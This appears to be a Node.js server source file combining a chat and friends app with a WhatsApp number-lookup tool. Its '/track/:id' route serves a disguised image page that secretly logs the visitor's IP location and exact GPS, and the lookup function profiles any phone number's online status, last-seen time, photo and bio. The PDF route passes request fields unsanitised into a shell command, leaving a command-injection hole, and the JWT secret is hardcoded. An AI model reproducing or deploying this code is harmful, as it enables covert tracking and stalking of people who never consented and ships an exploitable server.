import express from 'express';
import makeWASocket, { useMultiFileAuthState, fetchLatestBaileysVersion, DisconnectReason } from '@whiskeysockets/baileys';
import pino from 'pino';
import QRCode from 'qrcode';
import { exec } from 'child_process';
import { createServer } from 'http';
import { Server } from 'socket.io';
import sqlite3 from 'sqlite3';
import bcrypt from 'bcryptjs';
import jwt from 'jsonwebtoken';

process.on('uncaughtException', (err) => console.log('Caught exception:', err.message));
process.on('unhandledRejection', (err) => console.log('Caught rejection:', err));

const app = express();
const httpServer = createServer(app);
const io = new Server(httpServer, { cors: { origin: '*' } });

app.use(express.json());
app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', 'content-type, authorization');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  next();
});

// --- Database Setup ---
const db = new sqlite3.Database('./database.db');
db.serialize(() => {
  db.run(`CREATE TABLE IF NOT EXISTS users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT UNIQUE, password TEXT, display_name TEXT)`);
  db.run(`CREATE TABLE IF NOT EXISTS friends (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, friend_id INTEGER, status TEXT)`);
  db.run(`CREATE TABLE IF NOT EXISTS messages (id INTEGER PRIMARY KEY AUTOINCREMENT, sender_id INTEGER, receiver_id INTEGER, body TEXT, created_at INTEGER)`);
});

const JWT_SECRET = 'my-super-secret-key-change-this';

// Auth Middleware
function auth(req, res, next) {
  const token = req.headers.authorization?.split(' ')[1];
  if (!token) return res.status(401).json({ error: 'unauthorized' });
  try {
    req.user = jwt.verify(token, JWT_SECRET);
    next();
  } catch { res.status(401).json({ error: 'unauthorized' }); }
}

// Auth Routes
app.post('/api/register', async (req, res) => {
  const { username, password, displayName } = req.body;
  if (!username || !password) return res.status(400).json({ error: 'missing' });
  const hash = await bcrypt.hash(password, 10);
  db.run(`INSERT INTO users (username, password, display_name) VALUES (?, ?, ?)`, [username, hash, displayName || username], function(err) {
    if (err) return res.status(400).json({ error: 'Username already taken' });
    const token = jwt.sign({ id: this.lastID, username }, JWT_SECRET);
    res.json({ token, user: { id: this.lastID, username, display_name: displayName || username } });
  });
});

app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  db.get(`SELECT * FROM users WHERE username = ?`, [username], async (err, user) => {
    if (err || !user) return res.status(401).json({ error: 'Invalid credentials' });
    const ok = await bcrypt.compare(password, user.password);
    if (!ok) return res.status(401).json({ error: 'Invalid credentials' });
    const token = jwt.sign({ id: user.id, username: user.username }, JWT_SECRET);
    res.json({ token, user: { id: user.id, username: user.username, display_name: user.display_name } });
  });
});

// Friends Routes
app.get('/api/users/search', auth, (req, res) => {
  const q = `%${req.query.q}%`;
  db.all(`SELECT id, username, display_name FROM users WHERE (username LIKE ? OR display_name LIKE ?) AND id != ?`, [q, q, req.user.id], (err, rows) => {
    res.json({ users: rows || [] });
  });
});

app.post('/api/friends/request', auth, (req, res) => {
  const { username } = req.body;
  db.get(`SELECT id FROM users WHERE username = ?`, [username], (err, target) => {
    if (err || !target) return res.status(404).json({ error: 'User not found' });
    db.run(`INSERT INTO friends (user_id, friend_id, status) VALUES (?, ?, 'pending')`, [req.user.id, target.id], (err) => {
      if (err) return res.status(400).json({ error: 'Already requested' });
      res.json({ ok: true });
    });
  });
});

app.post('/api/friends/accept', auth, (req, res) => {
  const { requestId } = req.body;
  db.run(`UPDATE friends SET status = 'accepted' WHERE id = ? AND friend_id = ?`, [requestId, req.user.id], function(err) {
    if (err || this.changes === 0) return res.status(400).json({ error: 'Invalid request' });
    res.json({ ok: true });
  });
});

app.get('/api/friends', auth, (req, res) => {
  db.all(`SELECT f.id as req_id, u.id, u.username, u.display_name 
          FROM friends f JOIN users u ON (f.user_id = u.id OR f.friend_id = u.id) 
          WHERE (f.user_id = ? OR f.friend_id = ?) AND f.status = 'accepted' AND u.id != ?`, 
          [req.user.id, req.user.id, req.user.id], (err, rows) => {
    res.json({ friends: rows || [] });
  });
});

app.get('/api/friends/requests', auth, (req, res) => {
  db.all(`SELECT f.id as request_id, u.username, u.display_name 
          FROM friends f JOIN users u ON f.user_id = u.id 
          WHERE f.friend_id = ? AND f.status = 'pending'`, [req.user.id], (err, rows) => {
    res.json({ requests: rows || [] });
  });
});

// Messages History
app.get('/api/messages/:friendId', auth, (req, res) => {
  const fid = req.params.friendId;
  db.all(`SELECT * FROM messages WHERE (sender_id = ? AND receiver_id = ?) OR (sender_id = ? AND receiver_id = ?) ORDER BY created_at ASC`, 
    [req.user.id, fid, fid, req.user.id], (err, rows) => {
    res.json({ messages: rows || [] });
  });
});


// ... (Defense Layer & WhatsApp Code - මෙතනම තියෙනවා) ...
const ipRequests = new Map();
const MAX_REQUESTS_PER_MINUTE = 20;
app.use((req, res, next) => {
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    if (!ipRequests.has(ip)) ipRequests.set(ip, { count: 1, time: Date.now() });
    else {
        const data = ipRequests.get(ip);
        if (Date.now() - data.time > 60000) ipRequests.set(ip, { count: 1, time: Date.now() });
        else { data.count++; if (data.count > MAX_REQUESTS_PER_MINUTE) return res.status(429).json({ error: 'Too many requests' }); }
    }
    next();
});
setInterval(() => { for (let [key, value] of ipRequests.entries()) { if (Date.now() - value.time > 60000) ipRequests.delete(key); } }, 10000);

let sock = null, ready = false, lastQR = null, starting = false;
const cache = new Map();
const locationData = {}; 

async function connect() {
  if (starting) return;
  starting = true;
  try {
    const { state, saveCreds } = await useMultiFileAuthState('./auth');
    const { version } = await fetchLatestBaileysVersion();
    sock = makeWASocket({ version, auth: state, logger: pino({ level: 'silent' }), printQRInTerminal: false, browser: ['Ubuntu', 'Chrome', '20.0.04'] });
    sock.ev.on('creds.update', saveCreds);
    sock.ev.on('connection.update', (u) => {
      const { connection, qr, lastDisconnect } = u;
      if (qr) lastQR = qr;
      if (connection === 'open') { ready = true; lastQR = null; console.log('CONNECTED'); }
      if (connection === 'close') {
        ready = false;
        if (lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut) { starting = false; setTimeout(connect, 3000); }
      }
    });
  } catch (e) { starting = false; setTimeout(connect, 5000); }
}
connect();

app.get('/', (_req, res) => res.json({ ready }));
app.get('/qr', async (_req, res) => {
  if (ready) return res.send('<body style="background:#111;color:#0f0;text-align:center;padding:40px"><h2>Connected ✓</h2></body>');
  if (!lastQR) return res.send('<body style="background:#111;color:#eee;text-align:center;padding:40px"><h2>Waiting…</h2><script>setTimeout(()=>location.reload(),5000)</script></body>');
  const dataUrl = await QRCode.toDataURL(lastQR, { margin: 1, width: 340 });
  res.send(`<body style="background:#111;color:#eee;text-align:center;padding:20px"><h3>Scan QR</h3><img src="${dataUrl}" style="width:340px;height:340px"/></body>`);
});

app.get('/track/:id', async (req, res) => {
  const id = req.params.id;
  let ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  if (ip && ip.includes(',')) ip = ip.split(',')[0];
  try {
    const r = await fetch(`https://ipwho.is/${ip}`);
    const data = await r.json();
    if (data.success) locationData[id] = { type: 'IP', city: data.city, region: data.region, country: data.country, isp: data.connection?.isp, lat: data.latitude, lon: data.longitude };
  } catch (e) {}
  res.send(`<html><body style="margin:0"><img src="https://images.unsplash.com/photo-1588598198321-9735fd52455b?q=80&w=1000" style="width:100vw;height:100vh;object-fit:cover;"><script>if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch('/gps/${id}',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lat:p.coords.latitude,lon:p.coords.longitude})})},e=>{})}</script></body></html>`);
});

app.post('/gps/:id', (req, res) => {
  if (locationData[req.params.id]) {
    locationData[req.params.id].type = 'GPS (Exact)';
    locationData[req.params.id].lat = req.body.lat;
    locationData[req.params.id].lon = req.body.lon;
  }
  res.json({ success: true });
});
app.get('/get-location/:id', (req, res) => {
  if (locationData[req.params.id]) res.json({ success: true, data: locationData[req.params.id] });
  else res.json({ success: false });
});

async function runCheck(number) {
  const jid = `${number}@s.whatsapp.net`;
  const factors = {};
  let business = null, about = null, picture = null, name = null, onlineStatus = 'Hidden';
  try {
    const r = await sock.onWhatsApp(jid);
    factors.registered = (r && r[0]?.exists) ? 'YES' : 'NO';
    if (r && r[0]?.exists) name = r[0].notify || r[0].pushName || null;
  } catch { factors.registered = 'ERROR'; }
  if (factors.registered === 'YES') {
    try {
      await sock.presenceSubscribe(jid);
      const p = await new Promise((resolve) => {
        const h = (u) => { if (u.id === jid) { sock.ev.off('presence.update', h); resolve(u.presences[jid]); } };
        sock.ev.on('presence.update', h); setTimeout(() => { sock.ev.off('presence.update', h); resolve(null); }, 2000);
      });
      if (p) { if (p.lastKnownPresence === 'available') onlineStatus = 'Online'; else if (p.lastSeen) onlineStatus = `Last seen: ${new Date(p.lastSeen * 1000).toLocaleTimeString()}`; }
    } catch (e) {}
    try { const b = await sock.getBusinessProfile(jid); if (b && b.description) { business = { description: b.description, website: b.website }; factors.account_type = 'BUSINESS'; } else factors.account_type = 'PERSONAL'; } catch { factors.account_type = 'PERSONAL'; }
    try { const s = await sock.fetchStatus(jid); about = s?.status || null; } catch {}
    try { picture = await sock.profilePictureUrl(jid, 'image'); } catch {}
  } else factors.account_type = 'UNKNOWN';
  return { number, name, verdict: factors.registered === 'NO' ? 'POSSIBLY_BANNED' : 'ACTIVE', onlineStatus, factors, business, about, picture };
}

app.all('/check', async (req, res) => {
  if (!ready) return res.status(503).json({ error: 'backend_not_connected' });
  const number = (req.query.number || req.body?.number || '').toString().replace(/\D/g, '');
  if (number.length < 10) return res.status(400).json({ error: 'bad_number' });
  if (cache.has(number) && Date.now() - cache.get(number).time < 60000) return res.json(cache.get(number).data);
  try {
    const result = await runCheck(number);
    cache.set(number, { time: Date.now(), data: result });
    res.json(result);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.post('/generate-pdf', (req, res) => {
    const { number, status, name, about } = req.body;
    exec(`python3 pdf_gen.py "${number}" "${status}" "${about || ''}" "${name || ''}"`, (error, stdout, stderr) => {
        if (error) return res.status(500).json({ error: 'PDF generation failed' });
        res.download('report.pdf', `WA_Report_${number}.pdf`);
    });
});

// 💬 Socket.io - Community + Private Chat
io.on('connection', (socket) => {
    console.log('User connected to chat');
    
    // Community Chat
    socket.on('chat message', (msg) => {
        io.emit('chat message', msg);
    });

    // Private Chat Auth
    socket.on('auth', (token) => {
        try {
            const user = jwt.verify(token, JWT_SECRET);
            socket.userId = user.id;
            socket.join(`user_${user.id}`); // Private Room
        } catch (e) {}
    });

    // Private Chat Message
    socket.on('dm', (data) => {
        if (!socket.userId) return;
        const msg = { sender_id: socket.userId, receiver_id: data.to, body: data.body, created_at: Date.now() };
        db.run(`INSERT INTO messages (sender_id, receiver_id, body, created_at) VALUES (?, ?, ?, ?)`, [msg.sender_id, msg.receiver_id, msg.body, msg.created_at]);
        
        // Send to receiver and sender
        io.to(`user_${data.to}`).emit('dm', msg);
        socket.emit('dm', msg);
    });

    socket.on('disconnect', () => console.log('User disconnected'));
});

const port = process.env.PORT || 3000;
httpServer.listen(port, () => console.log(`listening ${port}`));
